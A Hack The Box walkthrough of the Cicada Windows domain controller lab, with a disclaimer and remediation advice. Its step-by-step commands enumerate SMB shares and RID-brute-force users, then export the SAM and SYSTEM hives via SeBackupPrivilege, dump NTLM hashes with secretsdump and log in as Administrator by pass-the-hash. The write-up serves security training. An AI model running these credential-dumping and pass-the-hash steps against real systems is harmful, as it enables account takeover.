# Cicada — Hack The Box Walkthrough

A walkthrough of the **Cicada** machine on Hack The Box, covering Windows Active Directory reconnaissance, SMB share enumeration, RID brute forcing, user discovery, password-hint discovery through enum4linux-ng, credential recovery, PowerShell backup-script analysis, WinRM access, Windows privilege enumeration, registry hive extraction, and local account hash recovery.

The initial Nmap scan identifies a Windows Server 2022 domain controller for `cicada.htb`. Anonymous SMB enumeration reveals several shares, including `HR`. The share contains an HR notice describing the organisation's password policy and a default-password convention. RID brute forcing and username extraction reveal domain accounts, while enum4linux-ng provides additional user descriptions. One description contains a password hint that helps identify a valid account credential.

With the recovered account credentials, further SMB enumeration exposes `Backup_script.ps1`. The script contains credentials for `emily.oscars` and shows how the account is used to perform a backup operation. The recovered credentials provide an Evil-WinRM session as `emily.oscars`, allowing retrieval of the user flag.

The `emily.oscars` account has `SeBackupPrivilege` enabled. This privilege can be abused in the lab to access protected registry hives. The report saves the local `SAM` and `SYSTEM` hives, downloads them to the attacking machine, and processes them with Impacket `secretsdump` to recover local account NTLM hashes. The Administrator hash is then used for pass-the-hash authentication with Evil-WinRM, completing the machine.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, credentials, hashes, and flags are lab-specific. The original screenshots include credential material; passwords and hashes are intentionally replaced with placeholders in this README.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Cicada |
| Difficulty | Easy |
| Operating System | Windows Server 2022 |
| Domain | `cicada.htb` |
| Target IP in report | `10.129.124.47` (HTB instance IP; changes per session) |
| Primary Services | DNS, Kerberos, RPC, SMB, LDAP, WinRM |
| Initial Enumeration | Anonymous SMB and RID brute forcing |
| Credential Discovery | HR password policy and user-description hint |
| Initial Access | SMB enumeration and backup-script credential discovery |
| Initial User | `emily.oscars` |
| Privilege Escalation | `SeBackupPrivilege` |
| Credential Extraction | SAM and SYSTEM hive analysis with Impacket |
| Final Technique | Pass-the-Hash |
| Final Access | Administrator |

## Scope

The assessment covers network service discovery, anonymous SMB enumeration, HR share inspection, RID brute forcing, username extraction, enum4linux-ng user enumeration, password-hint analysis, authenticated SMB access, PowerShell backup-script review, WinRM authentication, Windows privilege enumeration, registry hive backup, offline SAM hash extraction, pass-the-hash authentication, and final administrative access.

## Objectives

- Identify exposed services and the Active Directory domain.
- Enumerate SMB shares anonymously.
- Inspect the HR share and password-policy notice.
- Perform RID brute forcing to discover domain users and groups.
- Extract usernames from the RID enumeration output.
- Use enum4linux-ng to enumerate users and descriptions.
- Identify the password hint in a user description.
- Validate the recovered account credentials.
- Enumerate SMB shares as the recovered user.
- Retrieve and inspect `Backup_script.ps1`.
- Identify the `emily.oscars` credentials in the script.
- Establish an Evil-WinRM session and retrieve the user flag.
- Enumerate enabled Windows privileges.
- Confirm `SeBackupPrivilege`.
- Save and download the SAM and SYSTEM registry hives.
- Extract local account hashes with Impacket `secretsdump`.
- Authenticate as Administrator using pass-the-hash.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `smbclient` · `SMBMap` · `Impacket lookupsid` · `RID Brute Forcing` · `enum4linux-ng` · `PowerShell` · `Evil-WinRM` · `SeBackupPrivilege` · `reg.exe` · `SAM` · `SYSTEM Hive` · `Impacket secretsdump` · `NTLM` · `Pass-the-Hash`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Anonymous SMB enumeration
        |
        v
Discover HR share
        |
        v
Read HR password-policy notice
        |
        v
RID brute forcing with Impacket lookupsid
        |
        v
Extract discovered usernames
        |
        v
enum4linux-ng user enumeration
        |
        v
Find password hint in user description
        |
        v
Authenticate to SMB
        |
        v
Enumerate shares and retrieve Backup_script.ps1
        |
        v
Recover emily.oscars credentials from script
        |
        v
Evil-WinRM as emily.oscars
        |
        v
Retrieve user.txt
        |
        v
Enumerate Windows privileges
        |
        v
SeBackupPrivilege enabled
        |
        v
Save SAM and SYSTEM registry hives
        |
        v
Download hive files
        |
        v
Impacket secretsdump
        |
        v
Recover Administrator NTLM hash
        |
        v
Evil-WinRM pass-the-hash
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server 2022 host in the `cicada.htb` Active Directory domain. The exposed services include DNS, Kerberos, RPC, SMB, LDAP and WinRM. The domain controller's service information provides several paths for further enumeration.

![Cicada walkthrough evidence 01 — Nmap scan](assets/cicada-stage-01.png)

## SMB Enumeration and Initial Discovery

### 2. Enumerate SMB Shares Anonymously

Use `smbclient` to list the available shares without providing credentials:

```bash
smbclient -L //<TARGET_IP>/ -N
```

The report identifies several shares, including:

- `ADMIN$`
- `C$`
- `DEV`
- `HR`
- `IPC$`
- `NETLOGON`
- `SYSVOL`

The `HR` share is accessible and becomes the first source of useful information.

![Cicada walkthrough evidence 02 — Anonymous SMB share enumeration](assets/cicada-stage-02.png)

### 3. Inspect the HR Share

Connect to the HR share:

```bash
smbclient //<TARGET_IP>/HR -N
```

List the available files:

```text
ls
```

The share contains a file named `Notice from HR.txt`. Download and inspect it:

```text
get "Notice from HR.txt"
```

The notice describes the organisation's password policy and a default-password convention. This information is useful when assessing the user accounts discovered in the following enumeration stages. The actual password convention is not reproduced here.

![Cicada walkthrough evidence 03 — HR share and notice file](assets/cicada-stage-03.png)

### 4. Review the HR Password Notice

The notice provides guidance about the organisation's password requirements and the initial password format used for accounts. This is an important clue for the subsequent account-enumeration stage.

Treat any default-password convention as a security weakness: predictable initial passwords can allow an attacker to move from public information to authenticated access.

![Cicada walkthrough evidence 04 — HR password-policy notice](assets/cicada-stage-04.png)

## RID Brute Forcing and User Enumeration

### 5. Enumerate Domain SIDs with Impacket lookupsid

Use Impacket `lookupsid` to enumerate domain SIDs and associated account names:

```bash
impacket-lookupsid 'cicada.htb/anonymous@<TARGET_IP>' -no-pass
```

The report identifies domain groups and user accounts, including:

- `john.snow`
- `sarah.dantelia`
- `michael.wrightson`
- `david.orelious`
- `emily.oscars`

The output also identifies domain groups and built-in accounts. This provides a candidate username list for the next step.

![Cicada walkthrough evidence 05 — RID brute-force enumeration](assets/cicada-stage-05.png)

### 6. Extract the Usernames

Filter the `lookupsid` output to extract the discovered account names:

```bash
cat lookupsid.txt | grep 'SidTypeUser' | awk '{print $2}' > users.txt
```

Review the resulting list:

```bash
cat users.txt
```

Clean the list before using it in further enumeration. Keep group names and built-in accounts separate from normal user accounts.

![Cicada walkthrough evidence 06 — Extracted usernames](assets/cicada-stage-06.png)

### 7. Enumerate Users with enum4linux-ng

Use enum4linux-ng to gather additional domain information and user descriptions:

```bash
enum4linux-ng -A <TARGET_IP> \
  -u '<KNOWN_USERNAME>' \
  -p '<KNOWN_PASSWORD>'
```

The report identifies user information through RPC and other enumeration methods. One user's description contains a password reminder. This description provides a useful password clue for the account.

The original screenshot shows the discovered user descriptions and the password hint. The hint and recovered password are intentionally redacted from this public write-up.

![Cicada walkthrough evidence 07 — enum4linux-ng enumeration](assets/cicada-stage-07.png)

### 8. Review the User Description

The enum4linux-ng output identifies several users and their descriptions. The `david.orelious` description includes a password reminder.

Use the HR notice and this user description together to validate the account's likely password. Do not assume a password hint is correct without testing it against the authorised lab service.

![Cicada walkthrough evidence 08 — User description containing password hint](assets/cicada-stage-08.png)

## Authenticated SMB Enumeration

### 9. Connect to SMB as david.orelious

Use the recovered lab credentials to connect to the SMB share:

```bash
smbclient //<TARGET_IP>/DEV \
  -U 'david.orelious'
```

List the available files:

```text
ls
```

The report identifies `Backup_script.ps1`, which is downloaded for local review:

```text
get Backup_script.ps1
```

![Cicada walkthrough evidence 09 — SMB enumeration and backup-script retrieval](assets/cicada-stage-09.png)

### 10. Inspect Backup_script.ps1

Review the PowerShell script:

```powershell
Get-Content .\Backup_script.ps1
```

The script defines a source directory, destination directory, username and password, then uses a credential object to perform a backup operation. The report identifies credentials associated with `emily.oscars`.

The screenshot contains the plaintext password. It is intentionally replaced with a placeholder in this README.

The key finding is that a password has been embedded directly in a PowerShell script stored in an SMB share. Scripts containing credentials should be treated as secrets and protected accordingly.

![Cicada walkthrough evidence 10 — Backup script containing credentials](assets/cicada-stage-10.png)

## Initial Shell and User Flag

### 11. Establish an Evil-WinRM Session

Use the credentials recovered from the backup script to connect as `emily.oscars`:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'emily.oscars' \
  -p '<EMILY_OSCARS_PASSWORD>'
```

Verify the current identity:

```powershell
whoami
```

The report confirms a successful remote session in the `CICADA` domain.

![Cicada walkthrough evidence 11 — Evil-WinRM as emily.oscars](assets/cicada-stage-11.png)

### 12. Retrieve the User Flag

Navigate to the user's Desktop:

```powershell
cd C:\Users\emily.oscars\Desktop
dir
type user.txt
```

The screenshot confirms that `user.txt` is present and records successful retrieval of the user flag. The flag value is not repeated in this README.

![Cicada walkthrough evidence 12 — User flag retrieval](assets/cicada-stage-12.png)

## Privilege Enumeration

### 13. Enumerate Windows Privileges

Run:

```powershell
whoami /priv
```

The output shows that `SeBackupPrivilege` is enabled. Other enabled privileges are also visible, but the backup privilege is the key finding for the next stage.

`SeBackupPrivilege` is intended to allow authorised backup operations to read files while bypassing some normal file-system access checks. In this lab, it provides a route to access protected registry hive data.

![Cicada walkthrough evidence 13 — SeBackupPrivilege enabled](assets/cicada-stage-13.png)

## SAM and SYSTEM Hive Extraction

### 14. Create a Temporary Directory and Save the Registry Hives

Create a working directory and save the local SAM and SYSTEM hives:

```powershell
mkdir C:\Temp
reg save hklm\sam C:\Temp\sam
reg save hklm\system C:\Temp\system
```

The report confirms that both registry hive export operations complete successfully.

These files contain sensitive local account credential material. Keep them in a protected lab directory and remove them after the assessment.

![Cicada walkthrough evidence 14 — Saving SAM and SYSTEM registry hives](assets/cicada-stage-14.png)

### 15. Verify the Exported Hive Files

List the temporary directory:

```powershell
cd C:\Temp
dir
```

The report confirms that both files are present:

- `sam`
- `system`

![Cicada walkthrough evidence 15 — SAM and SYSTEM files](assets/cicada-stage-15.png)

### 16. Download the Registry Hives

Use the Evil-WinRM download command to transfer both files to the attacking machine:

```powershell
download sam
download system
```

The screenshots confirm that both downloads complete successfully.

![Cicada walkthrough evidence 16 — Downloading SAM and SYSTEM](assets/cicada-stage-16.png)

### 17. Extract Local Account Hashes with Impacket secretsdump

Process the downloaded hives using Impacket:

```bash
impacket-secretsdump \
  -sam sam \
  -system system \
  LOCAL > secretsdump.txt
```

This extracts local account credential material from the offline SAM database using the SYSTEM hive. Review the output for the local Administrator account.

![Cicada walkthrough evidence 17 — Impacket secretsdump command](assets/cicada-stage-17.png)

### 18. Review the Extracted Hashes

Inspect the results:

```bash
cat secretsdump.txt
```

The report shows the local account hash output, including the Administrator NTLM hash. The hash is intentionally omitted from this README because it is reusable authentication material.

![Cicada walkthrough evidence 18 — Extracted local account hashes](assets/cicada-stage-18.png)

## Administrator Access

### 19. Authenticate as Administrator with Pass-the-Hash

Use the recovered Administrator NTLM hash to establish an Evil-WinRM session:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'Administrator' \
  -H '<ADMINISTRATOR_NTLM_HASH>'
```

Verify the account context:

```powershell
whoami
```

The report confirms successful Administrator access using pass-the-hash authentication.

![Cicada walkthrough evidence 19 — Administrator pass-the-hash session](assets/cicada-stage-19.png)

### 20. Retrieve the Root Flag

Navigate to the Administrator Desktop and retrieve the root flag:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot confirms the presence of `root.txt` and successful retrieval of the root flag. The flag value is not repeated in this README.

![Cicada walkthrough evidence 20 — Root flag retrieval](assets/cicada-stage-20.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Anonymous SMB access | Medium | Exposes share names and public information |
| Password-policy information available in HR share | Medium | Helps attackers infer predictable initial passwords |
| RID brute forcing and user enumeration | Medium | Reveals valid domain usernames |
| Password hint stored in user description | High | Provides a route to account credential discovery |
| Credentials stored in a PowerShell backup script | Critical | Exposes a reusable domain account password |
| `SeBackupPrivilege` enabled for `emily.oscars` | High | Allows access to protected backup data |
| SAM and SYSTEM hives accessible through backup privilege | Critical | Enables offline extraction of local account hashes |
| Administrator NTLM hash recovered | Critical | Enables privileged pass-the-hash authentication |
| Administrator access obtained | Critical | Demonstrates full compromise of the host |

## Remediation Recommendations

- Disable anonymous SMB access unless there is a documented requirement.
- Restrict access to SMB shares, especially HR and development shares.
- Avoid storing password-policy details that reveal default-password conventions in broadly accessible files.
- Require unique, random initial passwords and force users to change them at first logon.
- Avoid placing password hints or secrets in Active Directory user descriptions.
- Monitor RID brute-force and account-enumeration activity.
- Remove plaintext credentials from PowerShell scripts and other automation files.
- Use a secure secrets manager or managed service identities for automation credentials.
- Rotate all credentials exposed in scripts and remove stale copies from SMB shares.
- Restrict WinRM access to approved management hosts and accounts.
- Assign `SeBackupPrivilege` only to trusted backup operators and dedicated backup identities.
- Review privileged user rights and group memberships regularly.
- Protect registry hives and backup files with strict access controls.
- Monitor registry hive export operations and suspicious access to SAM and SYSTEM.
- Restrict pass-the-hash exposure by using Credential Guard and reducing NTLM usage where feasible.
- Rotate local Administrator passwords with Windows LAPS.
- Monitor unusual remote logons and privileged account activity.
- Remove temporary hive files and securely clean up backup artifacts after authorised operations.

## References

- [Hack The Box — Cicada](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [SMBClient Manual](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)
- [Impacket](https://github.com/fortra/impacket)
- [enum4linux-ng](https://github.com/cddmp/enum4linux-ng)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [Microsoft — User Rights Assignment](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/user-rights-assignment)
- [Hacking Articles — Windows Privilege Escalation: SeBackupPrivilege](https://www.hackingarticles.in/windows-privilege-escalation-sebackupprivilege/)
- [MITRE ATT&CK — OS Credential Dumping: Security Account Manager](https://attack.mitre.org/techniques/T1003/002/)
- [MITRE ATT&CK — Pass the Hash](https://attack.mitre.org/techniques/T1550/002/)

---

*All 20 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order: Nmap scan; anonymous SMB share enumeration; HR share listing; HR password-policy notice; RID brute-force output; extracted usernames; enum4linux-ng enumeration; user-description password hint; authenticated SMB enumeration and backup-script retrieval; backup script with embedded credentials; Evil-WinRM session as emily.oscars; user flag; SeBackupPrivilege enumeration; SAM and SYSTEM hive export; exported hive files; hive downloads; secretsdump command; extracted local account hashes; Administrator pass-the-hash session; and root flag retrieval. Passwords and hashes shown in the source screenshots are not reproduced in this README. Replace the target IP with the address assigned to your current HTB instance.*
